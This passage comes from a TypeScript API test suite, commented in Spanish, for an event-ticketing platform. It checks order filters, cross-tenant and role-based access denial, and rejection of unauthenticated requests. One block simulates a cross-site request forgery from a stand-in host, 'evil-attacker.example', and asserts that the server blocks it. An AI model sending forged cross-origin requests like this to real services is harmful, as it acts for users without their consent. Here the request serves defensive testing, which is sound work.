    // Filtros GET /orders por status + rpCode + eventId
    const filteredOrdersRes = await h.request(
      `/api/v1/studio/orgs/${orgA.id}/orders?eventId=${evA.id}&status=paid&rpCode=valeria-qro`,
      { cookie: ownerA.cookie },
    );
    expect(filteredOrdersRes.status).toBe(200);
    const ordersBody = (await filteredOrdersRes.json()) as {
      orders: StudioOrderDto[];
      summary: { count: number; totalGrossCents: number };
    };
    expect(ordersBody.summary.count).toBe(1);
    expect(ordersBody.orders[0]?.orderCode).toBe("EV-ALFA-001");
    expect(ordersBody.summary.totalGrossCents).toBe(200_000);

    // Aislamiento estricto cross-tenant: ownerB en orgA -> 403 RBAC_FORBIDDEN
    const crossDash = await h.request(`/api/v1/studio/orgs/${orgA.id}/dashboard`, {
      cookie: ownerB.cookie,
    });
    expect(crossDash.status).toBe(403);
    expect(((await crossDash.json()) as { error: { code: string } }).error.code).toBe("RBAC_FORBIDDEN");

    const crossAudit = await h.request(`/api/v1/studio/orgs/${orgA.id}/audit-logs`, {
      cookie: ownerB.cookie,
    });
    expect(crossAudit.status).toBe(403);

    // RBAC por rol: promoter_manager NO puede editar precios ni leer audit_logs ni órdenes
    const promoterPatch = await h.request(
      `/api/v1/studio/orgs/${orgA.id}/events/${evA.id}/tiers/${evA.tiers[0]!.id}`,
      {
        method: "PATCH",
        cookie: promoterA.cookie,
        body: { priceCents: 120_000 },
      },
    );
    expect(promoterPatch.status).toBe(403);
    expect(((await promoterPatch.json()) as { error: { code: string } }).error.code).toBe(
      "RBAC_FORBIDDEN",
    );

    const promoterAudit = await h.request(`/api/v1/studio/orgs/${orgA.id}/audit-logs`, {
      cookie: promoterA.cookie,
    });
    expect(promoterAudit.status).toBe(403);

    const promoterOrders = await h.request(`/api/v1/studio/orgs/${orgA.id}/orders`, {
      cookie: promoterA.cookie,
    });
    expect(promoterOrders.status).toBe(403);

    // Protección CSRF por Origin en mutación
    const csrfRes = await h.request(`/api/v1/studio/orgs/${orgA.id}/events`, {
      method: "POST",
      cookie: ownerA.cookie,
      origin: "https://evil-attacker.example",
      body: {
        title: "Ataque CSRF",
        city: "cdmx",
        category: "musica",
        venueName: "Malicioso",
        startsAt: "2026-12-30T20:00:00-06:00",
        tiers: [{ name: "Free", kind: "general", priceCents: 0, capacity: 10 }],
      },
    });
    expect(csrfRes.status).toBe(403);
    expect(((await csrfRes.json()) as { error: { code: string } }).error.code).toBe(
      "CSRF_ORIGIN_FORBIDDEN",
    );

    // Sin sesión -> 401 AUTH_REQUIRED
    const unauthRes = await h.request(`/api/v1/studio/orgs/${orgA.id}/dashboard`);
    expect(unauthRes.status).toBe(401);
  });
});
